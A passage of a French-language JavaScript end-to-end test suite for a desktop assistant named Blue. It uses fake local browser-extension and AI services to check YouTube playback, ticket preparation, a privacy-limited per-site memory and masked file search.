        yt.url = 'https://www.youtube.com/watch?v=zzzzzzzzzzz'; yt.etape = 'video'; yt.gestes.length = 0;
        const d2 = await repLongue('mets lofi sur youtube'); const g2 = yt.gestes.slice(), u2 = yt.url;
        yt.consentement = true; yt.url = 'https://exemple.fr/'; yt.etape = 'autre'; yt.gestes.length = 0;
        const d3 = await repLongue('Joue du jazz sur YouTube'); const g3 = yt.gestes.slice(), u3 = yt.url;
        const sys1 = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        const tape = g => g.find(x => /^agir:remplir:4:/.test(x)) || '';
        chk(relieY === true && sys1 === sys0
          && g1[0] === 'onglet' && g1[1] === 'aller:https://www.youtube.com/:memeSite' && /^agir:remplir:4:.*chats/.test(tape(g1)) && g1.includes('agir:touche:4:Enter') && g1[g1.length - 1] === 'agir:cliquer:30:'
          && g1.indexOf(tape(g1)) < g1.indexOf('agir:touche:4:Enter') && u1 === 'https://www.youtube.com/watch?v=abcdefghijk' && /Je lance « Vidéo : .*chats.* » sur YouTube\./.test(d1)
          && g2[1] === 'aller:https://www.youtube.com/watch?v=zzzzzzzzzzz:reprendre' && /^agir:remplir:4:lofi/.test(tape(g2)) && g2[g2.length - 1] === 'agir:cliquer:30:' && /Je lance/.test(d2)
          && !tape(g3) && g3[g3.length - 1] === 'aller:https://www.youtube.com/watch?v=abcdefghijk:memeSite' && u3 === 'https://www.youtube.com/watch?v=abcdefghijk' && /Je lance/.test(d3),
          'relié, il joue sur YouTube sous vos yeux : YouTube devant, la recherche tapée dans son champ, Entrée, un clic sur la première vidéo reconnue à son titre ; l\'onglet déjà sur YouTube revient devant sans se recharger ; sans champ de recherche (un consentement), la vidéo par son adresse ; rien par le système',
          { relieY, sys0, sys1, g1, u1, d1: d1.slice(0, 160), g2, d2: d2.slice(0, 120), g3, u3, d3: d3.slice(0, 160) });
        await page.evaluate(() => window.bureau.navigateur.oublier()).catch(() => {});
        try { extY.fermer(); } catch (e) { }
      }
      await app.evaluate(() => { delete global.blueEtat.youtube; });
    }

    console.log('═══ LE TICKET AVEC UNE EXTENSION D\'AVANT L\'AGENT, ET « MOI SEUL » (04/12/2026)');
    {
      /* (04/12/2026, l'essai du ticket chez le propriétaire, son portail revenu) son navigateur gardait l'extension 0.3.0 :
         « je ne sais pas faire « voir » », et l'IA, aveugle, voulait ouvrir Google ; « moi seul » à « qui est touché ? »
         n'était pas compris ; le propriétaire : « pourquoi il ne prend pas la main sur la machine pour cliquer, créer le
         ticket, remplir le formulaire ». Une fausse extension qui se dit 0.3.0 et ne sait pas « voir » ; un faux service au
         format d'NVIDIA qui compte ce que l'agent lui enverrait. */
      const NvV = require(path.join(__dirname, '..', 'bureau', 'navigateur.cjs')), cryptoV = require('crypto'), netV = require('net');
      const idV = NvV.idDeCle(JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'navigateur', 'manifest.json'), 'utf8')).key);
      const vus = [];
      let extV = null;
      const clientV = origine => new Promise(ok => {
        const s = netV.connect(PORT_NAV, '127.0.0.1'), cle = cryptoV.randomBytes(16).toString('base64'); let tampon = Buffer.alloc(0), ouvert = false;
        const envoyer = o => { const d = Buffer.from(JSON.stringify(o)), m = cryptoV.randomBytes(4), n = d.length, h = n < 126 ? Buffer.from([0x81, 0x80 | n]) : Buffer.from([0x81, 0x80 | 126, n >> 8, n & 255]); const x = Buffer.alloc(n); for (let i = 0; i < n; i++) x[i] = d[i] ^ m[i & 3]; s.write(Buffer.concat([h, m, x])); };
        s.on('data', d => {
          tampon = Buffer.concat([tampon, d]);
          if (!ouvert) { const i = tampon.indexOf('\r\n\r\n'); if (i < 0) return; ouvert = /^HTTP\/1\.1 101/.test(tampon.slice(0, i).toString()); tampon = tampon.slice(i + 4); ok({ ouvert: ouvert, envoyer: envoyer, fermer: () => s.destroy() }); }
          while (tampon.length >= 2) {
            let n = tampon[1] & 127, p = 2; if (n === 126) { n = tampon.readUInt16BE(2); p = 4; } if (tampon.length < p + n) break;
            const op = tampon[0] & 15, d2 = tampon.slice(p, p + n); tampon = tampon.slice(p + n);
            if (op !== 1) continue; let m = null; try { m = JSON.parse(d2.toString()); } catch (e) { }
            /* l'extension d'avant : « voir » lui est inconnu, comme chez le propriétaire */
            if (m && m.type === 'commande') { vus.push(m.quoi); envoyer(m.quoi === 'voir' || m.quoi === 'agir' ? { type: 'reponse', id: m.id, ok: false, erreur: 'je ne sais pas faire « ' + m.quoi + ' » dans le navigateur' } : { type: 'reponse', id: m.id, ok: true, resultat: { titre: 'Onglet', url: 'https://exemple.fr/' } }); }
          }
        });
        s.on('error', () => { }); s.on('close', () => { if (!ouvert) ok({ ouvert: false, envoyer: () => { }, fermer: () => { } }); });
        s.write('GET /navigateur HTTP/1.1\r\nHost: 127.0.0.1:' + PORT_NAV + '\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ' + cle + '\r\nSec-WebSocket-Version: 13\r\nOrigin: ' + origine + '\r\n\r\n');
      });
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null, avaitI = fs.existsSync(cleI) ? fs.readFileSync(cleI) : null;
      const foV = await fauxOuvert(() => [appelO('v1', 'terminer', { resume: 'Fini.' })]);
      let relieV = false, version = '', questions = [], carteT = '', apres = '', carteE = '', itemE = '';
      try {
        try { fs.unlinkSync(cleP); } catch (e) { }
        fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'nvapi-essai-vieille\n');
        reglage({ ia: { service: 'nvidia', url: foV.url, modeles: ['nvidia/essai-vieille'], dabord: false }, pilote: {}, tickets: { nom: 'Servix Nuage', url: 'https://aide.exemple/sn/' } });
        await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]).catch(() => {});
        await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 }).catch(() => {});
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(500);
        await dire('Relie mon navigateur'); await confirmer();
        extV = await clientV('chrome-extension://' + idV); if (extV.ouvert) extV.envoyer({ type: 'decouverte', version: '0.3.0' });
        await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { polling: 200, timeout: 8000 }).catch(() => {});
        const e0 = await page.evaluate(() => window.bureau.navigateur.etat()); relieV = !!e0.relie; version = e0.version;
        await attendre(800);
        questions.push(await dire('Crée un ticket : essai, à ne pas traiter, mon imprimante n\'imprime plus'));
        questions.push(await dire('aucun')); questions.push(await dire('rien'));
        carteT = await dire('moi seul');
        const n0 = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
        await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => {}); await attendre(700);
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /prends la main sur votre écran pour cette tâche/.test(x.textContent)) && !window.blue.ile.engine.parle, n0, { polling: 200, timeout: 20000 }).catch(() => {});
        /* la carte de l'écran a ses boutons une fois son texte écrit */
        await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 30000 }).catch(() => {}); await attendre(300);
        const fin = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent), n0);
        apres = fin.filter(t => /ancienne/.test(t)).pop() || ''; carteE = fin.filter(t => /prends la main sur votre écran/.test(t)).pop() || '';
        itemE = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-carte-l > *')].map(x => x.textContent).join(' | ') : ''; });
        /* la carte de l'écran : « Annuler », rien ne commence */
        await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(600);
      } finally {
        await page.evaluate(() => window.bureau.navigateur.oublier()).catch(() => {});
        try { extV && extV.fermer(); } catch (e) { }
        foV.fermer();
        if (avaitI) fs.writeFileSync(cleI, avaitI); else { try { fs.unlinkSync(cleI); } catch (e) { } }
        if (avaitP) fs.writeFileSync(cleP, avaitP);
        reglage();
        await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]).catch(() => {});
        await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 }).catch(() => {});
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(500);
      }
      const agent = foV.requetes.filter(x => x.corps && x.corps.tools).length;
      chk(relieV && version === '0.3.0' && /urgence/.test(questions[2] || '') === false && /Quel est l'impact/.test(questions[2] || '')
        && /Impact\s*Faible/.test(carteT) && /Urgence\s*Faible/.test(carteT) && !/Je n'ai pas compris/.test(carteT)
        && /L'extension de Blue dans votre navigateur est l'ancienne \(0\.3\.0\)/.test(apres) && /Rechargez-la/.test(apres) && /je prends la main sur votre écran/.test(apres)
        && /Je prends la main sur votre écran pour cette tâche \?/.test(carteE) && /Préparer le ticket « Essai, à ne pas traiter, mon imprimante n'imprime plus » dans Servix Nuage, sans l'enregistrer/.test(itemE)
        && agent === 0 && !vus.includes('voir'),
        'le ticket avec une extension d\'avant l\'agent (0.3.0, qui ne sait pas « voir ») : « moi seul » dit l\'impact, « à ne pas traiter » l\'urgence, sans question ; après « Préparer », Blue reconnaît l\'extension à sa version, dit de la recharger, et propose de prendre la main sur l\'écran pour ce ticket (sans l\'enregistrer) ; rien ne part vers l\'IA de l\'agent, et « voir » n\'est pas tenté',
        { relieV, version, questions: questions.map(q => String(q).slice(0, 80)), carteT: carteT.slice(0, 400), apres: apres.slice(0, 300), carteE: carteE.slice(0, 120), itemE: itemE.slice(0, 200), agent, vus });
    }

    console.log('═══ LA MÉMOIRE D\'EXPÉRIENCE : CE QUI A MARCHÉ SUR UN SITE, REDONNÉ LA FOIS SUIVANTE (04/12/2026)');
    {
      /* (04/12/2026, le propriétaire : « une mémoire ou expérience user à blue … qu'il navigue mieux sur les interfaces des
         applications qu'il a déjà utilisées … si entre temps l'UI a été mise à jour, son expérience va alors mettre à jour la
         mémoire » ; choisi : « Locale seulement d'abord ») une fausse extension 0.4.1 montre un portail inventé (sa tuile,
         puis son formulaire) ; un faux service au format d'NVIDIA joue deux fois la même tâche. La première apprend ; la
         seconde reçoit, après la page, la recette du site (ses gestes par l'intitulé de l'élément, jamais une valeur tapée,
         ni l'adresse avec ses paramètres) ; la personne la lit (« qu'as-tu appris ? ») et l'oublie par une carte. */
      const NvM = require(path.join(__dirname, '..', 'bureau', 'navigateur.cjs')), cryptoM = require('crypto'), netM = require('net');
      const idM = NvM.idDeCle(JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'navigateur', 'manifest.json'), 'utf8')).key);
      let vueM = 'accueil'; const touchesM = [];
      const PAGES_M = {
        accueil: 'Page : Servix Nuage · https://aide.exemple/sn/portal?id=4242&qui=awa\nÉléments (2) :\n[1] cliquable « Signaler un incident »\n[2] lien « Mes demandes »',
        form: 'Page : Nouvel incident · https://aide.exemple/sn/portal?id=4242&qui=awa\nÉléments (3) :\n[3] champ « Titre » = ""\n[4] liste « Impact » = "Faible"\n[5] bouton « Enregistrer » (engage)'
      };
      let extM = null;
      const clientM = origine => new Promise(ok => {
        const s = netM.connect(PORT_NAV, '127.0.0.1'), cle = cryptoM.randomBytes(16).toString('base64'); let tampon = Buffer.alloc(0), ouvert = false;
        const envoyer = o => { const d = Buffer.from(JSON.stringify(o)), m = cryptoM.randomBytes(4), n = d.length, h = n < 126 ? Buffer.from([0x81, 0x80 | n]) : Buffer.from([0x81, 0x80 | 126, n >> 8, n & 255]); const x = Buffer.alloc(n); for (let i = 0; i < n; i++) x[i] = d[i] ^ m[i & 3]; s.write(Buffer.concat([h, m, x])); };
        s.on('data', d => {
          tampon = Buffer.concat([tampon, d]);
          if (!ouvert) { const i = tampon.indexOf('\r\n\r\n'); if (i < 0) return; ouvert = /^HTTP\/1\.1 101/.test(tampon.slice(0, i).toString()); tampon = tampon.slice(i + 4); ok({ ouvert: ouvert, envoyer: envoyer, fermer: () => s.destroy() }); }
          while (tampon.length >= 2) {
            let n = tampon[1] & 127, p = 2; if (n === 126) { n = tampon.readUInt16BE(2); p = 4; } if (tampon.length < p + n) break;
            const op = tampon[0] & 15, d2 = tampon.slice(p, p + n); tampon = tampon.slice(p + n);
            if (op !== 1) continue; let m = null; try { m = JSON.parse(d2.toString()); } catch (e) { }
            if (!m || m.type !== 'commande') continue;
            const a = m.args || {};
            let res = {};
            if (m.quoi === 'voir') res = { pret: 'complete', n: 3, texte: PAGES_M[vueM] };
            else if (m.quoi === 'aller') { vueM = 'accueil'; res = { url: String(a.url || '') }; }
            else if (m.quoi === 'agir') { if (a.faire === 'touche') touchesM.push(a.touche); if (a.faire === 'cliquer' && a.ref === 1) vueM = 'form'; res = a.faire === 'cliquer' && a.ref === 5 && !a.accorde ? { engage: true, texte: 'Enregistrer' } : { valeur: a.valeur || '' }; }
            else res = { titre: 'Servix Nuage', url: 'https://aide.exemple/sn/portal?id=4242&qui=awa' };
            envoyer({ type: 'reponse', id: m.id, ok: true, resultat: res });
          }
        });
        s.on('error', () => { }); s.on('close', () => { if (!ouvert) ok({ ouvert: false, envoyer: () => { }, fermer: () => { } }); });
        s.write('GET /navigateur HTTP/1.1\r\nHost: 127.0.0.1:' + PORT_NAV + '\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: ' + cle + '\r\nSec-WebSocket-Version: 13\r\nOrigin: ' + origine + '\r\n\r\n');
      });
      /* la même tâche, deux fois : ouvrir le portail, la tuile, le titre (une valeur qui porte un nom et un numéro), l'impact */
      let tourM = 0;
      const foM2 = await fauxOuvert((tour, j) => {
        if (!j.tools) return [];
        const n = tourM++;
        if (n === 0) return [appelO('m1', 'page__aller', { url: 'https://aide.exemple/sn/portal?id=4242&qui=awa' })];
        if (n === 1) return [appelO('m2', 'page__cliquer', { ref: 1 })];
        if (n === 2) return [appelO('m3', 'page__remplir', { ref: 3, valeur: 'Imprimante d\'Awa Koffi, dossier 4242' }), appelO('m4', 'page__choisir', { ref: 4, valeur: 'Élevé' })];
        /* Entrée dans le titre, sur une page qui a un bouton qui engage : refusée dans un ticket, jamais jouée */
        if (n === 3) return [appelO('m4b', 'page__touche', { ref: 3, touche: 'Enter' })];
        return [appelO('m5', 'terminer', { resume: 'Le formulaire est rempli ; je ne l\'enregistre pas.' })];
      });
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null, avaitI = fs.existsSync(cleI) ? fs.readFileSync(cleI) : null;
      const F_EXP = path.join(donnees, 'experience.json');
      let r1 = null, r2 = null, n1 = 0, fichier = '', liste = [], appris = '', carteO = '', apresO = [], err = '';
      try {
        try { fs.unlinkSync(cleP); } catch (e) { } try { fs.unlinkSync(F_EXP); } catch (e) { }
        fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'nvapi-essai-memoire\n');
        reglage({ ia: { service: 'nvidia', url: foM2.url, modeles: ['nvidia/essai-memoire'], dabord: false }, pilote: {} });
        await attendre(400);
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(400);
        await dire('Relie mon navigateur'); await confirmer();
        extM = await clientM('chrome-extension://' + idM); if (extM.ouvert) extM.envoyer({ type: 'decouverte', version: '0.4.1' });
        await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { polling: 200, timeout: 8000 }).catch(() => {});
        await attendre(500);
        const tacheM = 'Prépare un ticket « imprimante » dans Servix Nuage (https://aide.exemple/sn/), sans l\'enregistrer';
        r1 = await page.evaluate(t => window.bureau.agent.lancer(t, { sansEngager: true }), tacheM).catch(e => ({ erreur: String(e && e.message || e) }));
        n1 = foM2.requetes.length;
        try { fichier = fs.readFileSync(F_EXP, 'utf8'); } catch (e) { }
        tourM = 0; vueM = 'accueil';
        r2 = await page.evaluate(t => window.bureau.agent.lancer(t, { sansEngager: true }), tacheM.replace('imprimante', 'scanner')).catch(e => ({ erreur: String(e && e.message || e) }));
        liste = await page.evaluate(() => window.bureau.experience.lister()).catch(() => []);
        appris = await dire('Qu\'as-tu appris ?');
        carteO = await dire('Oublie ce que tu as appris sur aide.exemple');
        await confirmer(); await attendre(400);
        apresO = await page.evaluate(() => window.bureau.experience.lister()).catch(() => null);
      } catch (e) { err = String(e && e.stack || e).slice(0, 400); } finally {
        await page.evaluate(() => window.bureau.navigateur.oublier()).catch(() => {});
        try { extM && extM.fermer(); } catch (e) { }
        foM2.fermer();
        if (avaitI) fs.writeFileSync(cleI, avaitI); else { try { fs.unlinkSync(cleI); } catch (e) { } }
        if (avaitP) fs.writeFileSync(cleP, avaitP);
        reglage(); await attendre(300);
      }
      const sorties = q => (q.corps.messages || []).filter(m => m.role === 'tool').map(m => String(m.content || '')).join('\n');
      const avant = foM2.requetes.slice(0, n1).map(sorties).join('\n'), ensuite = foM2.requetes.slice(n1), dernier = ensuite.length ? sorties(ensuite[ensuite.length - 1]) : '';
      const rappelM = (/Mémoire de Blue pour aide\.exemple[\s\S]*?(?=\n\n|$)/.exec(dernier) || [''])[0];
      const sysM = ((foM2.requetes[0] && foM2.requetes[0].corps.messages || [])[0] || {}).content || '';
      const refusE = /Non fait : Entrée dans « Titre » enverrait ou validerait/.test(avant);
      chk(!err && r1 && r1.fin === 'fait' && r2 && r2.fin === 'fait' && !/Mémoire de Blue/.test(avant) && refusE && touchesM.length === 0 && !/appuie sur Enter/.test(rappelM) && /Mémoire de Blue/.test(sysM)
        && /1\. ouvre la page « \/sn\/portal » ; 2\. clique « Signaler un incident » ; 3\. remplit « Titre » ; 4\. choisit dans « Impact »/.test(rappelM) && (dernier.match(/Mémoire de Blue pour/g) || []).length === 1
        && !/Awa|4242|Élevé|Koffi|qui=|Enregistrer/.test(fichier) && /Signaler un incident/.test(fichier) && !/Awa|4242|Koffi|imprimante|scanner/.test(rappelM)
        && liste.length === 1 && liste[0].lieu === 'aide.exemple' && liste[0].buts[0].fait === 2
        && /Ce que j'ai appris, site par site/.test(appris) && /aide\.exemple/.test(appris) && /J'oublie ce que j'ai appris sur ce site \?/.test(carteO) && Array.isArray(apresO) && apresO.length === 0,
        'la mémoire d\'expérience : une tâche réussie dans le navigateur laisse la recette du site (ses gestes par l\'intitulé, sans valeur tapée, sans nom ni numéro, sans les paramètres de l\'adresse, sans le bouton qui engage refusé) ; la fois suivante, l\'IA la reçoit une fois, après la page ; « qu\'as-tu appris ? » la dit, « oublie … » l\'efface par une carte ; Entrée dans un champ d\'un formulaire qui engage n\'est pas jouée dans un ticket',
        { err, refusE, touchesM, r1: r1 && { fin: r1.fin, memoire: r1.memoire, erreur: r1.erreur }, r2: r2 && { fin: r2.fin, memoire: r2.memoire, erreur: r2.erreur }, avantM: /Mémoire de Blue/.test(avant), rappelM: rappelM.slice(0, 400), fichier: fichier.slice(0, 500), liste, appris: appris.slice(0, 200), carteO: carteO.slice(0, 160), apresO });
    }

    console.log('═══ LE TICKET MENÉ PAR L\'IA (04/12/2026)');
    {
      /* (04/12/2026, le propriétaire : « blue ne prend pas les décisions intelligemment … ses actions sont plutôt
         mécaniques » ; choisi : « L'IA mène ») l'IA d'abord lit la demande et la réécrit en ticket avec ce que la personne
         dit ou laisse entendre (« ça ne touche que moi » : impact faible ; « je suis bloqué » : urgence élevée ; ni message
         d'erreur ni essai) ; Blue ne redemande rien de cela et montre la carte du ticket tout de suite. Un faux service
         d'IA rend cette réécriture et garde ce qu'il reçoit. */
      const http = require('http'), recuT = [];
      const iaT = http.createServer((rq, rs) => { let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
        recuT.push(b);
        rs.writeHead(200, { 'Content-Type': 'application/json' });
        rs.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify({ reponse: '', choix: 0, demande: 'Crée un ticket : mon imprimante n\'imprime plus | impact : faible | urgence : élevée | erreur : aucun | essayé : rien' }) } }] }));
      }); });
      await new Promise(ok => iaT.listen(0, '127.0.0.1', ok));
      const recharger = async () => { await page.reload().catch(() => {}); await page.waitForFunction(() => window.blue && window.blue.ile && document.getElementById('blueQ'), null, { timeout: 20000, polling: 200 }).catch(() => {}); await attendre(1500); };
      let carteIA = '', ecrite = '';
      try {
        reglage({ ia: { url: 'http://127.0.0.1:' + iaT.address().port + '/v1/chat/completions', modeles: ['llama3.2'] }, tickets: { nom: 'Servix Nuage', url: 'https://aide.exemple/sn/' } }); await attendre(400);
        await page.evaluate(() => { localStorage.setItem('blue.bureau.ia.accord', '1'); localStorage.setItem('blue.bureau.preferences', JSON.stringify({ iaDabord: true })); });
        await recharger();
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(400);
        await dire('Fais un ticket, mon imprimante n\'imprime plus, ça ne touche que moi mais je suis bloqué pour mes devis');
        await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 20000 }).catch(() => {}); await attendre(300);
        carteIA = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
        await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(600);
        /* sans IA, la personne peut écrire ces champs elle-même */
        await page.evaluate(() => localStorage.removeItem('blue.bureau.preferences')); reglage({ tickets: { nom: 'Servix Nuage', url: 'https://aide.exemple/sn/' } }); await recharger();
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(400);
        ecrite = await dire('Crée un ticket : le scanner ne répond plus | impact : moyen | erreur : aucun | essayé : rien');
      } finally {
        iaT.close(); reglage();
        await page.evaluate(() => localStorage.removeItem('blue.bureau.preferences')).catch(() => {});
        await recharger();
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(400);
      }
      const sys = recuT.map(b => { try { return (JSON.parse(b).messages || []).filter(m => m.role === 'system').map(m => m.content).join(' '); } catch (e) { return ''; } }).join(' ');
      chk(/Je prépare ce ticket dans Servix Nuage/.test(carteIA) && /Sujet\s*Mon imprimante n'imprime plus/i.test(carteIA) && /Impact\s*Faible/.test(carteIA) && /Urgence\s*Élevé/.test(carteIA)
        && !/Quel est l'impact|message d'erreur \?|déjà essayé \?/.test(carteIA) && /Pour un ticket de support/.test(sys) && /« moi seul » est faible/.test(sys)
        && /Et l'urgence/.test(ecrite) && !/Quel est l'impact|message d'erreur|déjà essayé/.test(ecrite),
        'le ticket mené par l\'IA : sa réécriture dit l\'impact, l\'urgence, l\'erreur et ce qui a été essayé, et Blue montre la carte du ticket sans rien redemander ; sans IA, les champs écrits par la personne ne sont pas redemandés non plus, seul ce qui manque l\'est (l\'urgence)',
        { carteIA: carteIA.slice(0, 500), ecrite: ecrite.slice(0, 200), envois: recuT.length, regle: (/Pour un ticket de support[^»]*/.exec(sys) || [''])[0].slice(0, 120) });
    }

    console.log('═══ CE QUE L\'ESSAI DU 03/12 AU SOIR A MONTRÉ : LES FICHIERS QU\'IL SAIT CHERCHER, LA FENÊTRE ATTENDUE');
    {
      /* (03/12/2026, l'essai du propriétaire) « je cherche <un titre en .mp4 de neuf mots> » n'était pris par rien ; « je cherche
         X.jpg » revenait de l'IA d'abord en « Prends la main et cherche le fichier … », et Blue proposait de prendre l'écran ;
         un fichier hors des dossiers permis (Images, Musique) n'était jamais proposé ; un nom de dossier permis pris dans un
         identifiant (« Prenom_Nom_Famille ») partait masqué et revenait « Prenom_DOSSIER_1_Famille ». Puis « ouvre WhatsApp » :
         « Ouvert » avant que sa fenêtre soit là. */
      const http = require('http');
      /* le dossier personnel de l'application d'essai : un dossier temporaire, jamais celui du poste (on n'y écrit qu'alors) */
      const maison = await app.evaluate(() => (process.platform === 'win32' ? process.env.USERPROFILE : process.env.HOME) || '');
      const temporaire = path.resolve(maison).toLowerCase().startsWith(path.resolve(require('os').tmpdir()).toLowerCase()) || path.resolve(maison).toLowerCase().startsWith(path.resolve(tmp).toLowerCase());
      const MUS = path.join(maison, 'Music'), LONG = 'Artiste et Amie - Sur ces os [Official Audio].mp4';
      if (temporaire) { fs.mkdirSync(MUS, { recursive: true }); fs.writeFileSync(path.join(MUS, LONG), 'x'); }
      else chk(false, 'le dossier personnel de l\'application d\'essai est temporaire (rien ne s\'écrit dans celui du poste)', { maison });
      fs.mkdirSync(path.join(docs, 'Mireille'), { recursive: true }); fs.writeFileSync(path.join(docs, 'Awa_Mireille_Koffi.jpg'), 'x');
      const usAvant = await page.evaluate(() => window.bureau.racines.usuels());
      /* l'IA d'abord, qui réécrit une recherche de fichier en tâche d'écran ; et ce qui lui part */
      const partis = [];
      const iaS = http.createServer((rq, rs) => { let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
        let d = ''; try { const m = JSON.parse(b).messages || []; d = (/<demande>([\s\S]*?)<\/demande>/.exec((m.filter(x => x.role === 'user').pop() || {}).content || '') || [])[1] || ''; } catch (e) { }
        partis.push(d.trim());
        const demande = /FICHIER_1/.test(d) ? 'Prends la main et cherche le fichier FICHIER_1' : 'Cherche ' + d.trim().replace(/^je cherche /i, '');
        rs.writeHead(200, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify({ reponse: '', choix: 0, demande: demande }) } }] }));
      }); });
      await new Promise(ok => iaS.listen(0, '127.0.0.1', ok));
      const repsF = () => page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      const attendreRep = async (n, re, ms) => { await page.waitForFunction(([n, s]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(x.textContent)) && !window.blue.ile.engine.parle, [n, re.source], { polling: 150, timeout: ms || 12000 }).catch(() => {}); return page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent).join(' | '), n); };
      try {
        /* 1. le titre long, en Musique (pas encore permise) : une carte des dossiers usuels, puis il le trouve */
        reglage(); await attendre(300);
        let n0 = await repsF(); await dire('Je cherche ' + LONG);
        const carteM = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')]; return c.map(x => x.textContent.replace(/\s+/g, ' ').trim()); });
        await confirmer(); const trouveM = await attendreRep(n0, /J'ai trouvé/, 12000);
        /* 2. l'IA d'abord réécrit « je cherche X.jpg » en tâche d'écran : ses propres mots gagnent, le fichier est trouvé ici */
        /* l'IA d'abord se lit au montage : le choix de la personne (ses préférences), la page rechargée */
        reglage({ ia: { url: 'http://127.0.0.1:' + iaS.address().port + '/v1/chat/completions', modeles: ['llama3.2'] } }); await attendre(400);
        await page.evaluate(() => { localStorage.setItem('blue.bureau.ia.accord', '1'); localStorage.setItem('blue.bureau.preferences', JSON.stringify({ iaDabord: true })); });
        await page.reload(); await page.waitForFunction(() => window.blue && window.blue.ile && document.getElementById('blueQ'), null, { timeout: 20000, polling: 200 }).catch(() => {}); await attendre(1500);
        const accord = await page.evaluate(() => localStorage.getItem('blue.bureau.ia.accord') === '1');
        n0 = await repsF(); const rJ = await dire('Je cherche Awa_Mireille_Koffi.jpg'); const fin1 = await attendreRep(n0, /J'ai trouvé|prends la main|Je prends la main|il me faut/i, 12000);
        const cartePilote = await page.evaluate(() => /Je prends la main sur votre écran/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''));
        /* 3. le même nom sans extension : « Mireille », un dossier permis, n'y part pas masqué */
        n0 = await repsF(); await dire('Je cherche Awa_Mireille_Koffi'); const fin2 = await attendreRep(n0, /J'ai trouvé|Je ne trouve/, 12000);
        chk(carteM.some(x => /Musique/.test(x)) && /J'ai trouvé « Artiste et Amie - Sur ces os \[Official Audio\]\.mp4 »/.test(trouveM) && /Musique/.test(trouveM)
          && /J'ai trouvé « Awa_Mireille_Koffi\.jpg »/.test(fin1) && !cartePilote && /J'ai trouvé/.test(fin2) && /Awa_Mireille_Koffi/.test(fin2)
          && partis.some(x => /FICHIER_1/.test(x)) && !partis.some(x => /Awa_Mireille_Koffi\.jpg/i.test(x)) && !partis.some(x => /DOSSIER_/.test(x)),
          'un titre long en .mp4 se cherche ; hors des dossiers permis, une carte propose les dossiers usuels (Musique), puis il le trouve ; « IA d\'abord » reçoit le nom du fichier masqué, puis sa recherche locale gagne contre la réécriture en tâche d\'écran ; un dossier permis pris dans un identifiant ne part pas masqué',
          { carteM, usAvant, trouveM: trouveM.slice(0, 200), rJ: rJ.slice(0, 120), fin1: fin1.slice(0, 200), cartePilote, fin2: fin2.slice(0, 200), partis, accord });
      } finally {
        iaS.close(); reglage();
        await page.evaluate(ids => window.bureau.racines.poser(ids).catch(() => null), usAvant.filter(u => u.permis).map(u => u.id)).catch(() => {});
        await page.evaluate(() => localStorage.removeItem('blue.bureau.preferences')).catch(() => {});
